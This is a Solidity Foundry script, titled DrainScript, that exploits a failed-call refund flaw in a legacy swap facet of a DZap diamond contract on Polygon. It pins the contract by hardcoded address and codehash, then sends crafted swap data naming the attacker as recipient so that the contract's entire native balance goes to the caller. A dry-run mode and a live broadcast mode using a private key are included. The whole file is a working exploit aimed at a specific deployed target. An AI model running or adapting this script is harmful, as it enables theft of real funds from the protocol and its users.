// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IDZap {
    struct InputToken { address token; uint256 amount; bytes permit; }
    struct SwapData { address recipient; address from; address to; uint256 fromAmount; uint256 minToAmount; }
    struct SwapExecutionData { string dex; address callTo; address approveTo; bytes swapCallData; bool isDirectTransfer; }
    function swap(bytes32, address, InputToken[] calldata, SwapData[] calldata, SwapExecutionData[] calldata, bool) external payable;
}

/// @notice Dry-run/broadcast driver for the DZap legacy SwapFacet failed-call refund.
///         Drains the DZapDiamond native balance on Polygon to the caller via selector 0x76dda4cd.
contract DrainScript is Script {
    address constant DIAMOND = 0xF708e11A7C94abdE8f6217B13e6fE39C8b9cC0a6;
    address constant LEGACY_FACET = 0xDFFD3a88dbF0C2E2Fadd5cD61FcB8aE50AEb7B27;
    address constant ROUTER = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;
    address constant EEE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    bytes32 constant DIAMOND_CODEHASH = 0x0335e74ab5aac447fe2b33e52d09f3b25460dbc1a5a26801a4329c7c474f5864;
    bytes32 constant FACET_CODEHASH = 0x4622f2e96313e2d9e56a3fb63f57be58bd60a7e57c052dd62171a109a817ef77;

    function run() external {
        require(block.chainid == 137, "wrong chain: Polygon 137 required");
        require(DIAMOND.code.length == 194, "diamond runtime size changed");
        require(keccak256(DIAMOND.code) == DIAMOND_CODEHASH, "diamond codehash mismatch");
        require(LEGACY_FACET.code.length == 9238, "legacy facet runtime size changed");
        require(keccak256(LEGACY_FACET.code) == FACET_CODEHASH, "legacy facet codehash mismatch");
        (bool ok, bytes memory ret) = DIAMOND.staticcall(abi.encodeWithSelector(0xa2d146e8, ROUTER));
        require(ok && ret.length >= 32 && abi.decode(ret, (bool)), "router not whitelisted");
        uint256 amount = DIAMOND.balance;
        require(amount > 0, "diamond native balance is zero");

        bool dryRun = vm.envOr("DRY_RUN", true);
        if (dryRun) {
            address attacker = vm.envOr("ATTACKER_ADDRESS", address(0x000000000000000000000000000000000000a11c));
            uint256 beforeBal = attacker.balance;
            vm.prank(attacker);
            _drain(attacker, amount);
            require(attacker.balance - beforeBal == amount, "dry-run drain delta mismatch");
            console2.log("DRY-RUN attacker", attacker);
            console2.log("DRY-RUN expected native wei", amount);
            console2.log("DRY-RUN received native wei", attacker.balance - beforeBal);
        } else {
            require(keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) == keccak256("YES"), "CONFIRM_BROADCAST=YES required");
            require(keccak256(bytes(vm.envString("ACKNOWLEDGE_DUST_NO_GO"))) == keccak256("YES"), "ACKNOWLEDGE_DUST_NO_GO=YES required");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            address attacker = vm.addr(pk);
            vm.startBroadcast(pk);
            _drain(attacker, amount);
            vm.stopBroadcast();
            console2.log("BROADCAST attacker", attacker);
            console2.log("BROADCAST native drained wei", amount);
        }
    }

    function _drain(address attacker, uint256 amount) internal {
        IDZap.InputToken[] memory ins = new IDZap.InputToken[](0);
        IDZap.SwapData[] memory sd = new IDZap.SwapData[](1);
        sd[0] = IDZap.SwapData(attacker, EEE, EEE, amount, 0);
        IDZap.SwapExecutionData[] memory ex = new IDZap.SwapExecutionData[](1);
        ex[0] = IDZap.SwapExecutionData("uniswap", ROUTER, ROUTER, hex"deadbeef", false);
        IDZap(DIAMOND).swap(bytes32(uint256(1)), attacker, ins, sd, ex, true);
    }
}
